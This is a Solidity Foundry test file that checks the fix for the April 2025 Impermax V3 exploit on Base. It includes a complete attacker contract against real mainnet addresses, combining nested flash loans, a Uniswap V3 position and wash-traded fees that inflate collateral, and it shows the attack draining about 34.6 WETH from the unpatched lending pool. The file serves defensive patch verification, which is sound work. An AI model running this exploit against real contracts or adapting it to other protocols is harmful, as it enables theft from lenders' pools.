// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.13;

import "forge-std/Test.sol";

// Patch verification for the Impermax V3 exploit (Base, 26 April 2025).
//
// The fix (patch/fix.diff): TokenizedUniswapV3Position.getPositionData() no longer adds the
// position's uncollected Uniswap V3 fees to its collateral amounts (it added them at 100% at the
// current price and at 95% at the safety-margin prices). Collateral is valued on the position's
// liquidity only. This is the change Impermax made in impermax-v3-core after the incident
// (commits baa5e5e "Reduce FEE_COLLECTED_WEIGHT to 0" and 05f1369 "Remove feeCollected from
// underwater math").
//
// The patched runtime in patch/runtime/<address>.hex is the patched source (patch/src/...) compiled
// with the on-chain contract's exact compiler settings; it is built by crypto-training's
// scripts/build-poc-patch.mjs and is the same code the EVM Playground runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2025-04-ImpermaxV3_exp --match-path test/ImpermaxV3_patch.sol -vv

address constant BORROWABLE_WETH = 0x5d93f216f17c225a8B5fFA34e74B7133436281eE;
address constant MORPHO = 0xBBBBBbbBBb9cC5e90e3b3Af64bdAF62C37EEFFCb;
address constant WETH = 0x4200000000000000000000000000000000000006;
address constant USDC = 0x833589fCD6eDb6E08f4c7C32D4f71b54bdA02913;
address constant COLLATERAL = 0xc1D49fa32d150B31C4a5bf1Cbf23Cf7Ac99eaF7d;
address constant NFTLP = 0xa68F6075ae62eBD514d1600cb5035fa0E2210ef8;
address constant POOL_200 = 0x1C450D7d1FD98A0b04E30deCFc83497b33A4F608;
address constant POOL_500 = 0xd0b53D9277642d899DF5C87A3966A349A798F224;

uint160 constant MIN_SQRT_LIMIT = 4295128740;
uint160 constant MAX_SQRT_LIMIT = 1461446703485210103287273052203988822378723970341;

interface IToken {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}

interface IMorpho {
    function flashLoan(address token, uint256 assets, bytes calldata data) external;
}

interface IUniV3Pool {
    function swap(address recipient, bool zeroForOne, int256 amountSpecified, uint160 sqrtPriceLimitX96, bytes calldata data)
        external
        returns (int256 amount0, int256 amount1);
    function mint(address recipient, int24 tickLower, int24 tickUpper, uint128 amount, bytes calldata data)
        external
        returns (uint256 amount0, uint256 amount1);
    function slot0()
        external
        view
        returns (uint160 sqrtPriceX96, int24 tick, uint16, uint16, uint16, uint8, bool);
}

interface IBorrowable {
    function mint(address minter) external returns (uint256 mintTokens);
    function redeem(address redeemer) external returns (uint256 redeemAmount);
    function borrow(uint256 tokenId, address receiver, uint256 borrowAmount, bytes calldata data) external;
    function currentBorrowBalance(uint256 tokenId) external returns (uint256);
    function borrowBalance(uint256 tokenId) external view returns (uint256);
    function totalBorrows() external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
}

interface ICollateral {
    function mint(address to, uint256 tokenId) external;
    function redeem(address to, uint256 tokenId, uint256 percentage) external returns (uint256 redeemTokenId);
    function restructureBadDebt(uint256 tokenId) external;
    function canBorrow(uint256 tokenId, address borrowable, uint256 accountBorrows) external returns (bool);
    function safetyMarginSqrt() external view returns (uint256);
}

struct RealXY {
    uint256 realX;
    uint256 realY;
}

struct RealXYs {
    RealXY lowestPrice;
    RealXY currentPrice;
    RealXY highestPrice;
}

interface INFTLP {
    function mint(address to, uint24 fee, int24 tickLower, int24 tickUpper) external returns (uint256 newTokenId);
    function redeem(address to, uint256 tokenId) external returns (uint256 amount0, uint256 amount1);
    function reinvest(uint256 tokenId, address bountyTo) external returns (uint256 bounty0, uint256 bounty1);
    function transferFrom(address from, address to, uint256 tokenId) external;
    function ownerOf(uint256 tokenId) external view returns (address);
    function getPositionData(uint256 tokenId, uint256 safetyMarginSqrt)
        external
        returns (uint256 priceSqrtX96, RealXYs memory realXYs);
}

/// The DeFiHackLabs attack from test/ImpermaxV3_exp.sol, moved into its own contract (the same
/// logic the Playground deploys as ImpermaxV3Drain) so it can run against both versions.
contract ImpermaxV3Attacker {
    uint256 public constant borrowUSDC_amount = 22539727986604;
    uint256 public constant borrowWETH_amount = 10544813644832897955984;
    bool private inFlashLoan;

    function prep() external {
        IToken(WETH).approve(MORPHO, borrowWETH_amount);
    }

    function run() external {
        IMorpho(MORPHO).flashLoan(WETH, borrowWETH_amount, abi.encodePacked(uint256(1)));
    }

    function onMorphoFlashLoan(uint256, bytes memory) external {
        if (!inFlashLoan) {
            inFlashLoan = true;
            IToken(USDC).approve(MORPHO, borrowUSDC_amount);
            IMorpho(MORPHO).flashLoan(USDC, borrowUSDC_amount, abi.encodePacked(uint256(1)));
        } else {
            IUniV3Pool(POOL_200).swap(address(this), false, 1000000000, MAX_SQRT_LIMIT, abi.encodePacked(uint256(1)));

            IUniV3Pool(POOL_200).mint(NFTLP, -196216, -102028, 3315194000212825, abi.encodePacked(uint256(1)));
            uint256 tokenId = INFTLP(NFTLP).mint(address(this), 200, -196216, -102028);
            INFTLP(NFTLP).transferFrom(address(this), COLLATERAL, tokenId);
            ICollateral(COLLATERAL).mint(address(this), tokenId);

            IUniV3Pool(POOL_200).swap(address(this), true, -400000000000, MIN_SQRT_LIMIT, abi.encodePacked(uint256(1)));
            IUniV3Pool(POOL_200).swap(address(this), false, 400080026003, MAX_SQRT_LIMIT, abi.encodePacked(uint256(1)));

            INFTLP(NFTLP).reinvest(tokenId, address(this));

            for (uint256 i = 0; i < 100; i++) {
                IUniV3Pool(POOL_200).swap(address(this), true, -19400000000000, MIN_SQRT_LIMIT, abi.encodePacked(uint256(1)));
                IUniV3Pool(POOL_200).swap(address(this), false, 19403880776155, MAX_SQRT_LIMIT, abi.encodePacked(uint256(1)));
            }
            IUniV3Pool(POOL_200).swap(address(this), false, 100000, MAX_SQRT_LIMIT, abi.encodePacked(uint256(1)));

            INFTLP(NFTLP).getPositionData(tokenId, 1183215960000000000);

            IToken(WETH).transfer(BORROWABLE_WETH, 166988030575033714385);
            IBorrowable(BORROWABLE_WETH).mint(address(this));
            uint256 borrowAmount = IToken(WETH).balanceOf(BORROWABLE_WETH);
            IBorrowable(BORROWABLE_WETH).borrow(255, address(this), borrowAmount, "");

            INFTLP(NFTLP).reinvest(tokenId, address(this));
            ICollateral(COLLATERAL).restructureBadDebt(255);
            uint256 currentBorrowBalance = IBorrowable(BORROWABLE_WETH).currentBorrowBalance(tokenId);

            IToken(WETH).transfer(BORROWABLE_WETH, currentBorrowBalance);
            IBorrowable(BORROWABLE_WETH).borrow(tokenId, address(this), 0, "");
            ICollateral(COLLATERAL).redeem(address(this), tokenId, 1000000000000000000);
            INFTLP(NFTLP).redeem(address(this), tokenId);

            IUniV3Pool(POOL_200).swap(address(this), true, 14260200223938238, MIN_SQRT_LIMIT, abi.encodePacked(uint256(1)));

            IBorrowable(BORROWABLE_WETH).transfer(BORROWABLE_WETH, 120924566533707506470);
            IBorrowable(BORROWABLE_WETH).redeem(address(this));

            IUniV3Pool(POOL_500).swap(address(this), true, -19760825, MIN_SQRT_LIMIT, abi.encodePacked(uint256(1)));
        }
    }

    function onERC721Received(address, address, uint256, bytes memory) external pure returns (bytes4) {
        return this.onERC721Received.selector;
    }

    function uniswapV3SwapCallback(int256 amount0Delta, int256 amount1Delta, bytes calldata) external {
        require(msg.sender == POOL_200 || msg.sender == POOL_500, "Invalid pool caller");
        if (amount0Delta > 0) IToken(WETH).transfer(msg.sender, uint256(amount0Delta));
        else IToken(USDC).transfer(msg.sender, uint256(amount1Delta));
    }

    function uniswapV3MintCallback(uint256 amount0, uint256 amount1, bytes calldata) external {
        IToken(WETH).transfer(POOL_200, amount0);
        IToken(USDC).transfer(POOL_200, amount1);
    }
}

/// An honest LP: wraps a Uniswap V3 position, posts it as collateral, borrows, repays, redeems.
contract HonestLP {
    function openPosition(int24 tickLower, int24 tickUpper, uint128 liquidity) external returns (uint256 tokenId) {
        IUniV3Pool(POOL_200).mint(NFTLP, tickLower, tickUpper, liquidity, "");
        tokenId = INFTLP(NFTLP).mint(address(this), 200, tickLower, tickUpper);
        INFTLP(NFTLP).transferFrom(address(this), COLLATERAL, tokenId);
        ICollateral(COLLATERAL).mint(address(this), tokenId);
    }

    function borrow(uint256 tokenId, uint256 amount) external {
        IBorrowable(BORROWABLE_WETH).borrow(tokenId, address(this), amount, "");
    }

    function repayAll(uint256 tokenId) external {
        uint256 debt = IBorrowable(BORROWABLE_WETH).currentBorrowBalance(tokenId);
        IToken(WETH).transfer(BORROWABLE_WETH, debt);
        IBorrowable(BORROWABLE_WETH).borrow(tokenId, address(this), 0, "");
    }

    function closePosition(uint256 tokenId) external returns (uint256 amount0, uint256 amount1) {
        ICollateral(COLLATERAL).redeem(address(this), tokenId, 1e18);
        (amount0, amount1) = INFTLP(NFTLP).redeem(address(this), tokenId);
    }

    function onERC721Received(address, address, uint256, bytes memory) external pure returns (bytes4) {
        return this.onERC721Received.selector;
    }

    function uniswapV3MintCallback(uint256 amount0, uint256 amount1, bytes calldata) external {
        if (amount0 > 0) IToken(WETH).transfer(POOL_200, amount0);
        if (amount1 > 0) IToken(USDC).transfer(POOL_200, amount1);
    }
}

contract ImpermaxV3PatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0xa68f6075ae62ebd514d1600cb5035fa0e2210ef8.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8548", 29437439 - 1);
        vm.label(BORROWABLE_WETH, "ImpermaxV3Borrowable (WETH)");
        vm.label(COLLATERAL, "ImpermaxV3Collateral");
        vm.label(NFTLP, "TokenizedUniswapV3Position");
    }

    function _applyPatch() internal {
        vm.etch(NFTLP, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _deployAttacker() internal returns (ImpermaxV3Attacker attacker) {
        attacker = new ImpermaxV3Attacker();
        attacker.prep();
    }

    /// Control: on the original code the attack nets ~34.60 WETH out of the WETH lending pool.
    function test_vulnerable_selfRestructureDrainsPool() public {
        ImpermaxV3Attacker attacker = _deployAttacker();
        uint256 poolBefore = IToken(WETH).balanceOf(BORROWABLE_WETH);
        attacker.run();
        uint256 profit = IToken(WETH).balanceOf(address(attacker));
        emit log_named_decimal_uint("vulnerable: pool WETH before", poolBefore, 18);
        emit log_named_decimal_uint("vulnerable: pool WETH after", IToken(WETH).balanceOf(BORROWABLE_WETH), 18);
        emit log_named_decimal_uint("vulnerable: attacker WETH profit", profit, 18);
        assertEq(profit, 34596457749437561713, "attacker nets 34.596 WETH");
        assertLt(IToken(WETH).balanceOf(BORROWABLE_WETH) + 34 ether, poolBefore, "pool lost > 34 WETH");
    }

    /// The patched code: the same attack can no longer borrow against the wash-traded fees, so the
    /// whole transaction reverts and the lending pool keeps its WETH and its debt book.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        ImpermaxV3Attacker attacker = _deployAttacker();
        uint256 poolBefore = IToken(WETH).balanceOf(BORROWABLE_WETH);
        uint256 borrowsBefore = IBorrowable(BORROWABLE_WETH).totalBorrows();

        vm.expectRevert(bytes("ImpermaxV3Borrowable: INSUFFICIENT_LIQUIDITY"));
        attacker.run();

        emit log_named_decimal_uint("patched: pool WETH before", poolBefore, 18);
        emit log_named_decimal_uint("patched: pool WETH after", IToken(WETH).balanceOf(BORROWABLE_WETH), 18);
        assertEq(IToken(WETH).balanceOf(BORROWABLE_WETH), poolBefore, "pool WETH unchanged");
        assertEq(IBorrowable(BORROWABLE_WETH).totalBorrows(), borrowsBefore, "totalBorrows unchanged");
        assertEq(IToken(WETH).balanceOf(address(attacker)), 0, "attacker gains nothing");
    }

    /// Why it fails: with the fees removed, the attacker's position supports only a fraction of the
    /// pool. The same attack prefix (position + wash trades), stopped right before the borrow,
    /// shows canBorrow() refusing the full-pool loan on patched code while the original accepts it.
    function test_patched_feesNoLongerBackTheLoan() public {
        uint256 snap = vm.snapshotState();
        (RealXY memory vuln, bool vulnCanBorrow) = _attackPrefixValuation();
        vm.revertToState(snap);
        _applyPatch();
        (RealXY memory patched, bool patchedCanBorrow) = _attackPrefixValuation();

        emit log_named_decimal_uint("original: lowest-price WETH (incl. 95% of fees)", vuln.realX, 18);
        emit log_named_decimal_uint("original: lowest-price USDC (incl. 95% of fees)", vuln.realY, 6);
        emit log_named_decimal_uint("patched:  lowest-price WETH (liquidity only)", patched.realX, 18);
        emit log_named_decimal_uint("patched:  lowest-price USDC (liquidity only)", patched.realY, 6);
        assertTrue(vulnCanBorrow, "original: fee-inflated position can borrow the whole pool");
        assertFalse(patchedCanBorrow, "patched: liquidity alone cannot back the whole pool");
        assertLt(patched.realY, vuln.realY, "patched valuation excludes the fees");
    }

    /// The patch keeps lending working: an honest LP borrows against real liquidity, repays, and
    /// gets its liquidity back.
    function test_patched_honestLpBorrowRepayRedeem() public {
        _applyPatch();
        HonestLP lp = new HonestLP();
        deal(WETH, address(lp), 100 ether);
        deal(USDC, address(lp), 200_000e6);

        uint256 tokenId = lp.openPosition(-196216, -102028, 1e15);
        (, RealXYs memory xy) = INFTLP(NFTLP).getPositionData(tokenId, ICollateral(COLLATERAL).safetyMarginSqrt());
        emit log_named_decimal_uint("honest LP: position WETH at oracle price", xy.currentPrice.realX, 18);
        assertGt(xy.currentPrice.realX + xy.currentPrice.realY, 0, "position has value");

        uint256 before = IToken(WETH).balanceOf(address(lp));
        lp.borrow(tokenId, 2 ether);
        assertEq(IToken(WETH).balanceOf(address(lp)), before + 2 ether, "borrowed 2 WETH");
        assertGe(IBorrowable(BORROWABLE_WETH).borrowBalance(tokenId), 2 ether, "debt recorded");

        lp.repayAll(tokenId);
        assertEq(IBorrowable(BORROWABLE_WETH).borrowBalance(tokenId), 0, "debt repaid");

        (uint256 amount0, uint256 amount1) = lp.closePosition(tokenId);
        emit log_named_decimal_uint("honest LP: WETH back on redeem", amount0, 18);
        assertGt(amount0 + amount1, 0, "liquidity returned");
    }

    /// Runs the attack up to (not including) the borrow and returns the position's lowest-price
    /// token amounts and whether canBorrow() accepts a loan of the pool's whole WETH cash.
    function _attackPrefixValuation() internal returns (RealXY memory lowest, bool ok) {
        PrefixAttacker p = new PrefixAttacker();
        // Stand-in for the flash loans: same amounts, dealt directly.
        deal(WETH, address(p), 10544813644832897955984);
        deal(USDC, address(p), 22539727986604);
        (lowest, ok) = p.run();
    }
}

/// The attack's first half (position, wash trades, lender deposit), with the flash-loaned amounts
/// dealt up front, followed by a look at the position instead of the borrow.
contract PrefixAttacker {
    function run() external returns (RealXY memory lowest, bool ok) {
        IUniV3Pool(POOL_200).swap(address(this), false, 1000000000, MAX_SQRT_LIMIT, "");
        IUniV3Pool(POOL_200).mint(NFTLP, -196216, -102028, 3315194000212825, "");
        uint256 tokenId = INFTLP(NFTLP).mint(address(this), 200, -196216, -102028);
        INFTLP(NFTLP).transferFrom(address(this), COLLATERAL, tokenId);
        ICollateral(COLLATERAL).mint(address(this), tokenId);
        IUniV3Pool(POOL_200).swap(address(this), true, -400000000000, MIN_SQRT_LIMIT, "");
        IUniV3Pool(POOL_200).swap(address(this), false, 400080026003, MAX_SQRT_LIMIT, "");
        INFTLP(NFTLP).reinvest(tokenId, address(this));
        for (uint256 i = 0; i < 100; i++) {
            IUniV3Pool(POOL_200).swap(address(this), true, -19400000000000, MIN_SQRT_LIMIT, "");
            IUniV3Pool(POOL_200).swap(address(this), false, 19403880776155, MAX_SQRT_LIMIT, "");
        }
        IUniV3Pool(POOL_200).swap(address(this), false, 100000, MAX_SQRT_LIMIT, "");
        IToken(WETH).transfer(BORROWABLE_WETH, 166988030575033714385);
        IBorrowable(BORROWABLE_WETH).mint(address(this));

        (, RealXYs memory xy) = INFTLP(NFTLP).getPositionData(tokenId, ICollateral(COLLATERAL).safetyMarginSqrt());
        lowest = xy.lowestPrice;
        ok = ICollateral(COLLATERAL).canBorrow(tokenId, BORROWABLE_WETH, IToken(WETH).balanceOf(BORROWABLE_WETH));
    }

    function onERC721Received(address, address, uint256, bytes memory) external pure returns (bytes4) {
        return this.onERC721Received.selector;
    }

    function uniswapV3SwapCallback(int256 amount0Delta, int256 amount1Delta, bytes calldata) external {
        if (amount0Delta > 0) IToken(WETH).transfer(msg.sender, uint256(amount0Delta));
        else IToken(USDC).transfer(msg.sender, uint256(amount1Delta));
    }

    function uniswapV3MintCallback(uint256 amount0, uint256 amount1, bytes calldata) external {
        IToken(WETH).transfer(POOL_200, amount0);
        IToken(USDC).transfer(POOL_200, amount1);
    }
}
